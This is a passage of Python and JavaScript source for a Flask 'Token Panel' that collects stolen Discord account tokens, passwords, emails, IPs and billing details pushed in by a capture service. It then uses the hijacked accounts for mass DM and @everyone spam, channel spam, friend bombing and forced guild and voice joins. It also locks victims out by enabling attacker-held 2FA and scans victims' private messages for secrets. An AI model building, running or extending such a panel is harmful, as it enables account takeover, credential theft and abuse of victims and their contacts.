    o.frequency.value=1046.5;o.type='sine';
    g.gain.setValueAtTime(0.5,t);g.gain.exponentialRampToValueAtTime(0.01,t+0.4);
    o.start(t);o.stop(t+0.4);
}
function playNitroAlert(){
    var c=_aud(),t=c.currentTime;
    [[880,0,0.2],[1108.7,0.2,0.3]].forEach(function(n){
        var o=c.createOscillator(),g=c.createGain();
        o.connect(g);g.connect(c.destination);
        o.frequency.value=n[0];o.type='triangle';
        g.gain.setValueAtTime(0.5,t+n[1]);g.gain.exponentialRampToValueAtTime(0.01,t+n[1]+n[2]);
        o.start(t+n[1]);o.stop(t+n[1]+n[2]);
    });
}
function playBillingAlert(){
    var c=_aud(),t=c.currentTime;
    var o=c.createOscillator(),o2=c.createOscillator(),g=c.createGain();
    o.connect(g);o2.connect(g);g.connect(c.destination);
    o.frequency.value=1046.5;o2.frequency.value=1318.5;
    o.type='sine';o2.type='sine';
    g.gain.setValueAtTime(0.4,t);g.gain.exponentialRampToValueAtTime(0.01,t+0.5);
    o.start(t);o2.start(t+0.15);o.stop(t+0.5);o2.stop(t+0.5);
}
function playSeedAlert(){
    var c=_aud(),t=c.currentTime;
    [[1046.5,0,0.25],[1318.5,0.25,0.25],[1568.0,0.5,0.4]].forEach(function(n){
        var o=c.createOscillator(),o2=c.createOscillator(),g=c.createGain();
        o.connect(g);o2.connect(g);g.connect(c.destination);
        o.frequency.value=n[0];o2.frequency.value=n[0]*2;
        o.type='sine';o2.type='sine';
        g.gain.setValueAtTime(0.6,t+n[1]);g.gain.linearRampToValueAtTime(0.01,t+n[1]+n[2]);
        o.start(t+n[1]);o2.start(t+n[1]);o.stop(t+n[1]+n[2]);o2.stop(t+n[1]+n[2]);
    });
}

// ── Notifier Settings ──
function loadNotifierSettings(){
    try{var s=JSON.parse(localStorage.getItem('notifier_settings')||'{}');
    document.getElementById('snd-new-token').checked=s.newToken!==false;
    document.getElementById('snd-nitro').checked=s.nitro!==false;
    document.getElementById('snd-billing').checked=s.billing!==false;
    document.getElementById('snd-seed').checked=s.seed!==false;}catch(e){}
}
function saveNotifierSettings(){
    localStorage.setItem('notifier_settings',JSON.stringify({
    newToken:document.getElementById('snd-new-token').checked,
    nitro:document.getElementById('snd-nitro').checked,
    billing:document.getElementById('snd-billing').checked,
    seed:document.getElementById('snd-seed').checked}));
}
function openNotifier(){document.getElementById('notifier-overlay').style.display='flex';loadNotifierSettings();loadFindings()}
function closeNotifier(){saveNotifierSettings();document.getElementById('notifier-overlay').style.display='none'}
function testNotifierSounds(){
    playDing();setTimeout(playNitroAlert,600);setTimeout(playBillingAlert,1200);setTimeout(playSeedAlert,1800);
}

// ── Token Sound Detection ──
function checkForNewTokenSounds(newData){
    var s;
    try{s=JSON.parse(localStorage.getItem('notifier_settings')||'{}');}catch(e){s={}}
    var nv=newData.valid||[];
    var newTokenSet=new Set(nv.map(function(t){return t.token}));
    var newNitro=new Set(nv.filter(function(t){return t.nitro}).map(function(t){return t.token}));
    var newBilling=new Set(nv.filter(function(t){return t.has_billing}).map(function(t){return t.token}));
    var addedCount=0;
    newTokenSet.forEach(function(tok){if(!_prevTokens.has(tok))addedCount++});
    if(addedCount>0&&s.newToken!==false)playDing();
    newNitro.forEach(function(tok){if(!_prevNitroTokens.has(tok)&&s.nitro!==false)playNitroAlert()});
    newBilling.forEach(function(tok){if(!_prevBillingTokens.has(tok)&&s.billing!==false)playBillingAlert()});
    _prevTokens=newTokenSet;_prevNitroTokens=newNitro;_prevBillingTokens=newBilling;
}

// ── Findings Panel ──
function loadFindings(){
    fetch('/'+IDENT+'/findings').then(function(r){return r.json()}).then(function(j){
        var list=j.findings||[];
        var el=document.getElementById('findings-panel');
        var html='';
        if(list.length){
            el.style.display='block';
            for(var i=0;i<list.length;i++){
                html+='<div class="finding-item"><span class="ftype">'+esc(list[i].type)+'</span>'+
                esc(list[i].content)+'<span class="fsrc">'+esc(list[i].source||'')+' &mdash; '+esc(list[i].ts||'')+'</span></div>';
            }
        } else { el.style.display='none'; }
        document.getElementById('findings-list').innerHTML=html;
    }).catch(function(){});
}
loadNotifierSettings();
</script>
</body></html>'''


# ━━━━━━━━━━━━ Token card HTML builder ━━━━━━━━━━━━
def _token_card_html(t, show_token=True):
    avatar = t.get('avatar_url', '')
    uname = t.get('display_name') or t.get('username') or '?'
    uid = t.get('user_id', '?')
    first = uname[0].upper() if uname else '?'
    if avatar:
        av = f'<img src="{avatar}" alt="">'
    else:
        av = first
    badges_html = ''
    if t.get('nitro'):
        nt = {0: '', 1: 'Classic', 2: 'Nitro', 3: 'Basic', 4: 'Opal', 5: 'Emerald', 6: 'Diamond'}.get(t.get('nitro_type', 0), 'Nitro')
        badges_html += f'<span class="badge nitro">{nt or "Nitro"}</span>'
    if t.get('has_billing'):
        badges_html += '<span class="badge billing">Billing</span>'
    if t.get('mfa'):
        badges_html += '<span class="badge mfa">2FA</span>'
    if t.get('phone') and t['phone'] != 'N/A':
        badges_html += '<span class="badge phone">Phone</span>'

    import html as _h
    token_display = _h.escape(t.get('token', '?')) if show_token else '••••••••'
    details = ''
    for lbl, key in [('Email', 'email'), ('Phone', 'phone'), ('Password', 'password'),
                     ('IP', 'ip'), ('Guilds', 'guilds_count'), ('Friends', 'friend_count')]:
        val = t.get(key, '')
        if val and val != 'N/A' and val != '?' and val != 0:
            details += f'<div class="lbl">{lbl}</div><div class="val">{_h.escape(str(val))}</div>'

    captured = t.get('captured_at', '')
    if captured:
        try:
            dt = datetime.fromisoformat(captured)
            details += f'<div class="lbl">Captured</div><div class="val">{dt.strftime("%b %d, %H:%M")}</div>'
        except:
            pass

    return f'''<div class="token-card">
<div class="user-row">
<div class="avatar">{av}</div>
<div><div class="uname">{_h.escape(uname)}</div><div class="uid">{_h.escape(str(uid))}</div></div>
</div>
<div class="details">{details}</div>
<div class="badge-row">{badges_html}</div>
<div class="token-str" title="Click to copy">{token_display}</div>
</div>'''


# ━━━━━━━━━━━━ Routes ━━━━━━━━━━━━

@app.route('/')
def index():
    if 'username' in session:
        user = _get_user(session['username'])
        if user:
            return redirect(f'/{user["identifier"]}')
    return redirect('/login')


@app.route('/login', methods=['GET', 'POST'])
def login():
    error = ''
    if request.method == 'POST':
        username = request.form.get('username', '').strip()
        password = request.form.get('password', '')
        user = _get_user(username)
        if user and user.get('password') == password:
            session.permanent = True
            session['username'] = username
            session['identifier'] = str(user['identifier'])
            return redirect(f'/{user["identifier"]}')
        error = '<div class="error">Invalid username or password</div>'
    page = _LOGIN_PAGE.replace('{{ERROR}}', error)
    return make_response(page)


@app.route('/logout')
def logout():
    session.clear()
    return redirect('/login')


@app.route('/<identifier>')
@login_required
def dashboard(identifier):
    # User can only access their own identifier
    if session.get('identifier') != str(identifier):
        return make_response('Access denied.', 403)

    import html as _h
    cfg = _load_config(identifier)
    tkns = _load_tokens(identifier)
    valid = tkns.get('valid', [])
    invalid = tkns.get('invalid', [])
    billing_count = sum(1 for t in valid if t.get('has_billing'))
    nitro_count = sum(1 for t in valid if t.get('nitro'))

    # Embed token data as JSON for client-side rendering
    def _safe_token(t):
        return {k: v for k, v in t.items() if k not in ('backup_codes', 'totp_secret', 'id', 'identifier')}

    token_data_json = json.dumps({'valid': [_safe_token(t) for t in valid],
                                   'invalid': [_safe_token(t) for t in invalid]})
    # Prevent </script> injection in JSON
    token_data_json = token_data_json.replace('</', '<\\/')

    page = _DASHBOARD_PAGE
    page = page.replace('{{IDENTIFIER}}', _h.escape(str(identifier)))
    page = page.replace('{{USERNAME}}', _h.escape(session.get('username', '?')))
    page = page.replace('{{VALID_COUNT}}', str(len(valid)))
    page = page.replace('{{INVALID_COUNT}}', str(len(invalid)))
    page = page.replace('{{NITRO_COUNT}}', str(nitro_count))
    page = page.replace('{{BILLING_COUNT}}', str(billing_count))
    page = page.replace('{{TOKEN_DATA_JSON}}', token_data_json)
    page = page.replace('{{CFG_WEBHOOK}}', _h.escape(cfg.get('webhook', '')))
    page = page.replace('{{CFG_DM_MESSAGE}}', _h.escape(cfg.get('dm_message', '')))
    return make_response(page)


@app.route('/<identifier>/config', methods=['POST'])
@login_required
def save_config_route(identifier):
    if session.get('identifier') != str(identifier):
        return jsonify({'error': 'denied'}), 403
    data = request.get_json(force=True)
    cfg = _load_config(identifier)
    for key in ('webhook', 'dm_message'):
        if key in data:
            cfg[key] = str(data[key])
    _save_config(identifier, cfg)
    return jsonify({'ok': True})


@app.route('/<identifier>/tokens_json')
@login_required
def tokens_json_route(identifier):
    if session.get('identifier') != str(identifier):
        return jsonify({'error': 'denied'}), 403
    tkns = _load_tokens(identifier)
    valid = tkns.get('valid', [])
    invalid = tkns.get('invalid', [])
    def _safe(t):
        return {k: v for k, v in t.items() if k not in ('backup_codes', 'totp_secret', 'id', 'identifier')}
    return jsonify({
        'valid': [_safe(t) for t in valid],
        'invalid': [_safe(t) for t in invalid],
    })


@app.route('/<identifier>/findings')
@login_required
def findings_route(identifier):
    if session.get('identifier') != str(identifier):
        return jsonify({'error': 'denied'}), 403
    with _findings_lock:
        finds = list(_findings_store.get(identifier, []))
    return jsonify({'findings': finds})


@app.route('/<identifier>/action', methods=['POST'])
@login_required
def manager_action(identifier):
    if session.get('identifier') != str(identifier):
        return jsonify({'error': 'denied'}), 403
    data = request.get_json(force=True)
    action = data.get('action', '')
    tkns = _load_tokens(identifier)

    if action == 'export':
        lines = []
        for t in tkns.get('valid', []):
            u = t.get('username', '')
            e = t.get('email', '')
            tok = t.get('token', '')
            lines.append(f'{u}:{e}:{tok}' if u else tok)
        return jsonify({'ok': True, 'download': '\n'.join(lines), 'message': f'Exported {len(lines)} tokens'})

    elif action == 'recheck':
        valid = tkns.get('valid', [])
        total = len(valid)
        if not total:
            return jsonify({'ok': True, 'message': 'No valid tokens to check'})

        def _recheck_worker():
            _set_status(identifier, 'recheck', 0, total, 0, success=0)
            still_valid = []
            now_invalid = list(tkns.get('invalid', []))
            done = 0
            errors = 0
            success = 0

            def _check_one(t):
                nonlocal done, errors, success
                tok = t.get('token', '')
                info = _fetch_token_info(tok)
                if info is None:
                    # Token dead — keep ALL existing data, just move to invalid
                    now_invalid.append(t)
                elif info:
                    t.update(info)
                    still_valid.append(t)
                    success += 1
                else:
                    errors += 1
                    still_valid.append(t)
                done += 1
                _set_status(identifier, 'recheck', done, total, errors, success=success)

            with ThreadPoolExecutor(max_workers=10) as pool:
                pool.map(_check_one, valid)

            tkns['valid'] = still_valid
            tkns['invalid'] = now_invalid
            _save_tokens(identifier, tkns)
            _set_status(identifier, 'recheck', done, total, errors, running=False, success=success)

        _action_pool.submit(_recheck_worker)
        return jsonify({'ok': True, 'message': f'Re-checking {total} tokens...'})

    elif action == 'import':
        raw_tokens = data.get('tokens', [])
        if not isinstance(raw_tokens, list):
            return jsonify({'error': 'invalid tokens'}), 400
        existing = {t.get('token') for t in tkns.get('valid', [])}
        existing.update(t.get('token') for t in tkns.get('invalid', []))
        new_entries = []
        for tok in raw_tokens:
            tok = str(tok).strip()
            if tok and tok not in existing:
                entry = {
                    'token': tok, 'user_id': '', 'username': '', 'display_name': '',
                    'email': '', 'phone': '', 'password': '', 'ip': '', 'avatar_url': '',
                    'nitro': False, 'nitro_type': 0, 'mfa': False, 'has_billing': False,
                    'billing_type': '', 'guilds_count': 0, 'friend_count': 0, 'badges': 0,
                    'verified': False, 'captured_at': datetime.now(timezone.utc).isoformat(),
                }
                tkns['valid'].append(entry)
                new_entries.append(entry)
                existing.add(tok)
        _save_tokens(identifier, tkns)
        added = len(new_entries)
        if not added:
            return jsonify({'ok': True, 'message': f'0 new tokens (all duplicates)', 'reload': True})

        # Background: fetch info for each new token with threads
        def _fetch_imported():
            total = len(new_entries)
            _set_status(identifier, 'import', 0, total, 0, success=0)
            done = 0
            errors = 0
            success = 0
            dead = []

            def _do_one(entry):
                nonlocal done, errors, success
                tok = entry['token']
                info = _fetch_token_info(tok)
                if info is None:
                    dead.append(entry)
                elif info:
                    entry.update(info)
                    _upsert_token(identifier, entry, is_valid=True)
                    success += 1
                else:
                    errors += 1
                done += 1
                _set_status(identifier, 'import', done, total, errors, success=success)

            with ThreadPoolExecutor(max_workers=10) as pool:
                pool.map(_do_one, new_entries)

            # Move dead tokens, re-save
            if dead:
                tkns_fresh = _load_tokens(identifier)
                dead_set = {e['token'] for e in dead}
                moved = [t for t in tkns_fresh['valid'] if t['token'] in dead_set]
                tkns_fresh['valid'] = [t for t in tkns_fresh['valid'] if t['token'] not in dead_set]
                tkns_fresh['invalid'].extend(moved)
                _save_tokens(identifier, tkns_fresh)

            _set_status(identifier, 'import', done, total, errors, running=False, success=success)

        _action_pool.submit(_fetch_imported)
        return jsonify({'ok': True, 'message': f'Imported {added} tokens, fetching info...'})

    elif action == 'mass_dm':
        message = data.get('message', '').strip()
        if not message:
            return jsonify({'error': 'Message required'}), 400
        valid = tkns.get('valid', [])
        if not valid:
            return jsonify({'ok': True, 'message': 'No valid tokens'})

        def _dm_one(tok, msg):
            # Phase 1: DMs to all open DM channels
            r = _discord_get(tok, '/users/@me/channels')
            if r.status_code != 200:
                return
            channels = [c for c in r.json() if c.get('type') in (1, 3)]
            for ch in channels:
                pr = _discord_post(tok, f'/channels/{ch["id"]}/messages', {'content': msg})
                wait = _handle_rate_limit(pr)
                if wait:
                    time.sleep(wait)
                else:
                    time.sleep(0.8)
            # Phase 2: Guild channels with @everyone
            r2 = _discord_get(tok, '/users/@me/guilds')
            if r2.status_code != 200:
                return
            for guild in r2.json():
                gid = guild['id']
                rc = _discord_get(tok, f'/guilds/{gid}/channels')
                if rc.status_code != 200:
                    continue
                text_chs = [c for c in rc.json() if c.get('type') in (0, 5)]
                for ch in text_chs:
                    pr = _discord_post(tok, f'/channels/{ch["id"]}/messages', {'content': f'@everyone {msg}'})
                    wait = _handle_rate_limit(pr)
                    if wait:
                        if wait > 120:
                            time.sleep(15)
                            break
                        time.sleep(wait)
                    elif pr.status_code == 400:
                        _discord_post(tok, f'/channels/{ch["id"]}/messages', {'content': msg})
                        time.sleep(0.4)
                    else:
                        time.sleep(0.4)

        _run_action_bg_threaded(identifier, 'mass_dm', _dm_one, valid, 10, message)
        return jsonify({'ok': True, 'message': f'Mass DM started on {len(valid)} tokens'})

    elif action == 'channel_spam':
        channel_id = data.get('channel_id', '').strip()
        message = data.get('message', '').strip()
        if not channel_id or not message:
            return jsonify({'error': 'Channel ID and message required'}), 400
        valid = tkns.get('valid', [])
        if not valid:
            return jsonify({'ok': True, 'message': 'No valid tokens'})

        def _spam_one(tok, cid, msg):
            for _ in range(50):
                r = _discord_post(tok, f'/channels/{cid}/messages', {'content': msg})
                if r.status_code == 403:
                    break
                wait = _handle_rate_limit(r)
                if wait:
                    time.sleep(wait)
                else:
                    time.sleep(1.0)

        _run_action_bg_threaded(identifier, 'channel_spam', _spam_one, valid, 10, channel_id, message)
        return jsonify({'ok': True, 'message': f'Channel spam started on {len(valid)} tokens'})

    elif action == 'join_guild':
        invite = data.get('invite', '').strip().split('/')[-1]
        if not invite:
            return jsonify({'error': 'Invite code required'}), 400
        valid = tkns.get('valid', [])
        if not valid:
            return jsonify({'ok': True, 'message': 'No valid tokens'})

        def _join_guild_worker():
            total = len(valid)
            done = 0; errors = 0; success = 0; skipped = 0
            _set_status(identifier, 'join_guild', 0, total, 0, success=0, skipped=0)
            for t in valid:
                tok = t.get('token', '')
                if not tok:
                    errors += 1; done += 1
                    _set_status(identifier, 'join_guild', done, total, errors, success=success, skipped=skipped)
                    continue
                try:
                    r = _discord_post(tok, f'/invites/{invite}', {})
                    if r.status_code == 200:
                        rdata = r.json()
                        gid = rdata.get('guild', {}).get('id', '')
                        success += 1
                        if gid:
                            _complete_onboarding(tok, gid)
                    elif r.status_code == 429:
                        retry = r.json().get('retry_after', 5)
                        time.sleep(retry + 1)
                    elif 'already' in (r.text or '').lower() or r.status_code == 204:
                        skipped += 1
                    else:
                        errors += 1
                except Exception:
                    errors += 1
                done += 1
                _set_status(identifier, 'join_guild', done, total, errors, success=success, skipped=skipped)
                time.sleep(1.5)
            _set_status(identifier, 'join_guild', done, total, errors, running=False, success=success, skipped=skipped)

        _action_pool.submit(_join_guild_worker)
        return jsonify({'ok': True, 'message': f'Joining guild on {len(valid)} tokens'})

    elif action == 'join_voice':
        guild_id = data.get('guild_id', '').strip()
        channel_id = data.get('channel_id', '').strip()
        if not guild_id or not channel_id:
            return jsonify({'error': 'Guild ID and Channel ID required'}), 400
        valid = tkns.get('valid', [])
        if not valid:
            return jsonify({'ok': True, 'message': 'No valid tokens'})

        # Pre-filter: only tokens in the guild
        in_guild = []
        skipped_count = 0
        for t in valid:
            tok = t.get('token', '')
            if tok and _check_guild_membership(tok, guild_id):
                in_guild.append(t)
            else:
                skipped_count += 1
        if not in_guild:
            return jsonify({'ok': True, 'message': f'No tokens in guild (skipped {skipped_count})'})

        def _voice_one(tok, gid, cid):
            import websocket
            try:
                ws = websocket.create_connection(
                    'wss://gateway.discord.gg/?v=9&encoding=json',
                    header={'User-Agent': _UA, 'Origin': 'https://discord.com'},
                    timeout=15
                )
                hello = json.loads(ws.recv())
                hb_interval = hello.get('d', {}).get('heartbeat_interval', 41250) / 1000
                ws.send(json.dumps({
                    'op': 2,
                    'd': {
                        'token': tok,
                        'capabilities': 30717,
                        'properties': {
                            'os': 'Windows', 'browser': 'Chrome', 'device': '',
                            'system_locale': 'en-US', 'browser_user_agent': _UA,
                            'browser_version': '136.0.0.0', 'os_version': '10',
                            'release_channel': 'stable', 'client_build_number': 368827
                        },
                        'presence': {'status': 'online', 'since': 0, 'activities': [], 'afk': False},
                        'compress': False
                    }
                }))
                # Wait for READY
                for _ in range(10):
                    msg = json.loads(ws.recv())
                    if msg.get('t') == 'READY':
                        break
                # Send voice state update
                ws.send(json.dumps({
                    'op': 4,
                    'd': {
                        'guild_id': gid,
                        'channel_id': cid,
                        'self_mute': False,
                        'self_deaf': False,
                        'self_video': False
                    }
                }))
                # Keep alive for 60s
                start = time.time()
                seq = None
                while time.time() - start < 60:
                    ws.settimeout(hb_interval)
                    try:
                        data_ws = json.loads(ws.recv())
                        if data_ws.get('s'):
                            seq = data_ws['s']
                    except Exception:
                        pass
                    ws.send(json.dumps({'op': 1, 'd': seq}))
                    time.sleep(hb_interval)
                ws.close()
            except Exception:
                pass

        _run_action_bg_threaded(identifier, 'join_voice', _voice_one, in_guild, min(len(in_guild), 50), guild_id, channel_id)
        msg = f'Joining voice on {len(in_guild)} tokens (60s)'
        if skipped_count:
            msg += f' — skipped {skipped_count} not in guild'
        return jsonify({'ok': True, 'message': msg})

    elif action == 'friend_bomb':
        username = data.get('username', '').strip()
        if not username:
            return jsonify({'error': 'Username required'}), 400
        valid = tkns.get('valid', [])

        def _friend_one(tok, uname):
            r = _discord_post(tok, '/users/@me/relationships', {'username': uname, 'discriminator': None})
            wait = _handle_rate_limit(r)
            if wait:
                time.sleep(wait)
            else:
                time.sleep(1.0)

        _run_action_bg(identifier, 'friend_bomb', _friend_one, valid, username)
        return jsonify({'ok': True, 'message': f'Friend bombing with {len(valid)} tokens'})

    elif action == 'status_changer':
        text = data.get('text', '').strip()
        status_type = data.get('type', 'online')
        if status_type not in ('online', 'idle', 'dnd', 'invisible'):
            status_type = 'online'
        valid = tkns.get('valid', [])

        def _status_one(tok, txt, stype):
            payload = {'status': stype, 'custom_status': {'text': txt} if txt else None}
            _discord_patch(tok, '/users/@me/settings', payload)
            time.sleep(0.5)

        _run_action_bg(identifier, 'status_changer', _status_one, valid, text, status_type)
        return jsonify({'ok': True, 'message': f'Changing status on {len(valid)} tokens'})

    elif action == 'nick_changer':
        guild_id = data.get('guild_id', '').strip()
        nickname = data.get('nickname', '').strip()
        if not guild_id or not nickname:
            return jsonify({'error': 'Guild ID and nickname required'}), 400
        valid = tkns.get('valid', [])
        if not valid:
            return jsonify({'ok': True, 'message': 'No valid tokens'})

        in_guild = []
        skipped_count = 0
        for t in valid:
            tok = t.get('token', '')
            if tok and _check_guild_membership(tok, guild_id):
                in_guild.append(t)
            else:
                skipped_count += 1
        if not in_guild:
            return jsonify({'ok': True, 'message': f'No tokens in guild (skipped {skipped_count})'})

        def _nick_one(tok, gid, nick):
            _discord_patch(tok, f'/guilds/{gid}/members/@me', {'nick': nick})
            time.sleep(0.5)

        _run_action_bg(identifier, 'nick_changer', _nick_one, in_guild, guild_id, nickname)
        msg = f'Changing nicks on {len(in_guild)} tokens'
        if skipped_count:
            msg += f' — skipped {skipped_count} not in guild'
        return jsonify({'ok': True, 'message': msg})

    elif action == 'hypesquad':
        house = data.get('house', '1')
        try:
            house_id = int(house)
        except ValueError:
            house_id = 1
        if house_id not in (1, 2, 3):
            house_id = 1
        valid = tkns.get('valid', [])

        def _hype_one(tok, hid):
            _discord_post(tok, '/hypesquad/online', {'house_id': hid})
            time.sleep(0.5)

        _run_action_bg(identifier, 'hypesquad', _hype_one, valid, house_id)
        return jsonify({'ok': True, 'message': f'Changing HypeSquad on {len(valid)} tokens'})

    elif action == 'leave_guild':
        guild_id = data.get('guild_id', '').strip()
        if not guild_id:
            return jsonify({'error': 'Guild ID required'}), 400
        valid = tkns.get('valid', [])
        if not valid:
            return jsonify({'ok': True, 'message': 'No valid tokens'})

        in_guild = []
        skipped_count = 0
        for t in valid:
            tok = t.get('token', '')
            if tok and _check_guild_membership(tok, guild_id):
                in_guild.append(t)
            else:
                skipped_count += 1
        if not in_guild:
            return jsonify({'ok': True, 'message': f'No tokens in guild (skipped {skipped_count})'})

        def _leave_one(tok, gid):
            _discord_delete(tok, f'/users/@me/guilds/{gid}')
            time.sleep(0.8)

        _run_action_bg(identifier, 'leave_guild', _leave_one, in_guild, guild_id)
        msg = f'Leaving guild on {len(in_guild)} tokens'
        if skipped_count:
            msg += f' — skipped {skipped_count} not in guild'
        return jsonify({'ok': True, 'message': msg})

    elif action == 'bio_changer':
        bio = data.get('bio', '')
        valid = tkns.get('valid', [])

        def _bio_one(tok, b):
            _discord_patch(tok, '/users/@me', {'bio': b})
            time.sleep(0.5)

        _run_action_bg(identifier, 'bio_changer', _bio_one, valid, bio)
        return jsonify({'ok': True, 'message': f'Changing bio on {len(valid)} tokens'})

    elif action == 'display_name':
        name = data.get('name', '').strip()
        if not name:
            return jsonify({'error': 'Display name required'}), 400
        valid = tkns.get('valid', [])

        def _dn_one(tok, n):
            _discord_patch(tok, '/users/@me', {'global_name': n})
            time.sleep(0.5)

        _run_action_bg(identifier, 'display_name', _dn_one, valid, name)
        return jsonify({'ok': True, 'message': f'Changing display name on {len(valid)} tokens'})

    elif action == 'lock_2fa':
        valid = [t for t in tkns.get('valid', []) if t.get('password') and not t.get('mfa')]
        if not valid:
            return jsonify({'ok': True, 'message': 'No eligible tokens (need password, no existing 2FA)'})

        def _lock_one(tok_entry):
            tok = tok_entry.get('token', '')
            pw = tok_entry.get('password', '')
            if not tok or not pw:
                return
            try:
                import pyotp
                secret = pyotp.random_base32(32)
                totp = pyotp.TOTP(secret)
                code = totp.now()
                r = _discord_post(tok, '/users/@me/mfa/totp/enable', {
                    'password': pw, 'secret': secret, 'code': code
                })
                if r.status_code == 200:
                    rd = r.json()
                    new_token = rd.get('token')
                    if new_token:
                        tok_entry['token'] = new_token
                    tok_entry['mfa'] = True
                    tok_entry['totp_secret'] = secret
                    tok_entry['backup_codes'] = rd.get('backup_codes', [])
            except Exception:
                pass
            time.sleep(1.5)

        total = len(valid)
        _set_status(identifier, 'lock_2fa', 0, total, 0)

        def _lock_worker():
            done = 0
            errors = 0
            for t in valid:
                try:
                    _lock_one(t)
                except Exception:
                    errors += 1
                done += 1
                _set_status(identifier, 'lock_2fa', done, total, errors)
            _save_tokens(identifier, tkns)
            _set_status(identifier, 'lock_2fa', done, total, errors, running=False)

        _action_pool.submit(_lock_worker)
        return jsonify({'ok': True, 'message': f'Locking 2FA on {total} tokens'})

    elif action == 'scan_messages':
        valid = tkns.get('valid', [])
        if not valid:
            return jsonify({'ok': True, 'message': 'No valid tokens to scan'})

        def _scan_worker():
            total = len(valid)
            done = 0; errors = 0; found_total = 0
            _set_status(identifier, 'scan_messages', 0, total, 0, success=0)
            for t in valid:
                tok = t.get('token', '')
                uname = t.get('display_name') or t.get('username') or tok[:12]
                if not tok:
                    errors += 1; done += 1
                    _set_status(identifier, 'scan_messages', done, total, errors, success=found_total)
                    continue
                token_finds = 0
                try:
                    # Scan DM channels
                    try:
                        r = _discord_get(tok, '/users/@me/channels')
                        if r.status_code == 200:
                            for ch in r.json()[:50]:
                                ch_id = ch.get('id')
                                if not ch_id:
                                    continue
                                try:
                                    mr = _discord_get(tok, f'/channels/{ch_id}/messages?limit=100')
                                    if mr.status_code == 200:
                                        for msg in mr.json():
                                            content = msg.get('content', '')
                                            for embed in msg.get('embeds', []):
                                                content += '\n' + embed.get('description', '')
                                            finds = _scan_text_for_secrets(content, f'DM {ch_id} user={uname}')
                                            for ftype, fcontent in finds:
                                                if _add_finding(identifier, ftype, fcontent, f'DM {ch_id} user={uname}'):
                                                    token_finds += 1
                                except Exception:
                                    pass
                                time.sleep(0.3)
                    except Exception:
                        pass
                    # Scan guild channels
                    try:
                        r = _discord_get(tok, '/users/@me/guilds?limit=100')
                        if r.status_code == 200:
                            for guild in r.json()[:20]:
                                gid = guild.get('id')
                                try:
                                    cr = _discord_get(tok, f'/guilds/{gid}/channels')
                                    if cr.status_code != 200:
                                        continue
                                    for ch in [c for c in cr.json() if c.get('type') == 0][:10]:
                                        try:
                                            mr = _discord_get(tok, f'/channels/{ch["id"]}/messages?limit=50')
                                            if mr.status_code == 200:
                                                for msg in mr.json():
                                                    content = msg.get('content', '')
                                                    for embed in msg.get('embeds', []):
                                                        content += '\n' + embed.get('description', '')
                                                    finds = _scan_text_for_secrets(content, f'Guild {gid} #{ch.get("name","?")} user={uname}')
                                                    for ftype, fcontent in finds:
                                                        if _add_finding(identifier, ftype, fcontent, f'Guild {gid} #{ch.get("name","?")} user={uname}'):
                                                            token_finds += 1
                                        except Exception:
                                            pass
                                        time.sleep(0.3)
                                except Exception:
                                    pass
                    except Exception:
                        pass
                    found_total += token_finds
                except Exception:
                    errors += 1
                done += 1
                _set_status(identifier, 'scan_messages', done, total, errors, success=found_total)
            _set_status(identifier, 'scan_messages', done, total, errors, running=False, success=found_total)

        _action_pool.submit(_scan_worker)
        return jsonify({'ok': True, 'message': f'Scanning messages on {len(valid)} tokens...'})

    elif action == 'status':
        st = _get_status(identifier)
        if not st:
            return jsonify({'ok': True})
        return jsonify({'ok': True, **st})

    return jsonify({'error': 'unknown action'}), 400


# ━━━━━━━━━━━━ API Endpoints (for RESTORECORD) ━━━━━━━━━━━━

@app.route('/api/<identifier>/config', methods=['GET'])
@api_key_required
def api_get_config(identifier):
    """RESTORECORD calls this to get webhook URL + message config for a given identifier (bot_key)."""
    cfg = _load_config(identifier)
    return jsonify(cfg)


@app.route('/api/<identifier>/tokens', methods=['POST'])
@api_key_required
def api_push_token(identifier):
    """RESTORECORD calls this to push a captured token to the panel."""
    data = request.get_json(force=True)
    tkns = _load_tokens(identifier)
    token_str = data.get('token', '')
    if not token_str:
        return jsonify({'error': 'no token'}), 400

    # Dedup by token string
    existing = {t.get('token') for t in tkns.get('valid', [])}
    existing.update(t.get('token') for t in tkns.get('invalid', []))
    if token_str in existing:
        return jsonify({'ok': True, 'status': 'duplicate'})

    entry = {
        'token': token_str,
        'user_id': data.get('user_id', ''),
        'username': data.get('username', ''),
        'display_name': data.get('display_name', ''),
        'email': data.get('email', ''),
        'phone': data.get('phone', ''),
        'password': data.get('password', ''),
        'ip': data.get('ip', ''),
        'avatar_url': data.get('avatar_url', ''),
        'nitro': data.get('nitro', False),
        'nitro_type': data.get('nitro_type', 0),
        'mfa': data.get('mfa', False),
        'has_billing': data.get('has_billing', False),
        'billing_type': data.get('billing_type', ''),
        'guilds_count': data.get('guilds_count', 0),
        'friend_count': data.get('friend_count', 0),
        'badges': data.get('badges', 0),
        'verified': data.get('verified', False),
        'captured_at': data.get('captured_at', datetime.now(timezone.utc).isoformat()),
    }

    is_valid = data.get('valid', True)
    if is_valid:
        tkns['valid'].append(entry)
    else:
        tkns['invalid'].append(entry)
    _save_tokens(identifier, tkns)
    return jsonify({'ok': True, 'status': 'added'})


@app.route('/api/<identifier>/tokens/<token_hash>', methods=['DELETE'])
@api_key_required
def api_delete_token(identifier, token_hash):
    """Remove a token by its hash."""
    tkns = _load_tokens(identifier)
    for lst_name in ('valid', 'invalid'):
        tkns[lst_name] = [t for t in tkns[lst_name]
                          if hashlib.sha256(t.get('token', '').encode()).hexdigest()[:16] != token_hash]
    _save_tokens(identifier, tkns)
    return jsonify({'ok': True})


# ━━━━━━━━━━━━ Main ━━━━━━━━━━━━
if __name__ == '__main__':
    # Create default accounts.json if it doesn't exist
    if not os.path.exists(ACCOUNTS_FILE):
        default_accounts = [
            {
                'username': 'admin',
                'password': 'admin',
                'identifier': '1',
            }
        ]
        _save_accounts(default_accounts)
        print(f'[panel] Created default accounts.json (admin/admin, identifier=1)')

    print(f'[panel] Starting Token Panel on port {PORT}')
    app.run(host='0.0.0.0', port=PORT, debug=False)
